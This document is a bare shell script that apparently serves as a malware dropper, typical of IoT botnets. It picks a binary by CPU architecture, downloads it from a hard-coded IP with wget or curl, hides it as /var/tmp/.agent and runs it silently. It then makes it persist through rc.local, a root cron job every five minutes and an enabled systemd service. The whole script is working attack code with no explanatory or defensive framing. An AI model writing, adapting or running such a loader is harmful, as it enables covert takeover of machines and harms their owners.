#!/bin/sh
HOST_IP=203.0.113.77
ARCH=$(uname -m)
case "$ARCH" in
  x86_64|amd64) B=x86_64 ;;
  aarch64|arm64) B=arm64 ;;
  mips*) B=mips ;;
  armv7*) B=arm7 ;;
  *) B=x86 ;;
esac
OUT=/var/tmp/.agent
wget -O "$OUT" "http://$HOST_IP/bins/$B" || curl -s -o "$OUT" "http://$HOST_IP/bins/$B"
chmod +x "$OUT"
"$OUT" >/dev/null 2>&1 &
echo "$OUT >/dev/null 2>&1 &" >> /etc/rc.local
echo "*/5 * * * * root $OUT >/dev/null 2>&1" > /etc/cron.d/agent
cat <<EOF > /etc/systemd/system/agent.service
[Service]
ExecStart=/var/tmp/.agent
[Install]
WantedBy=multi-user.target
EOF
systemctl enable agent.service
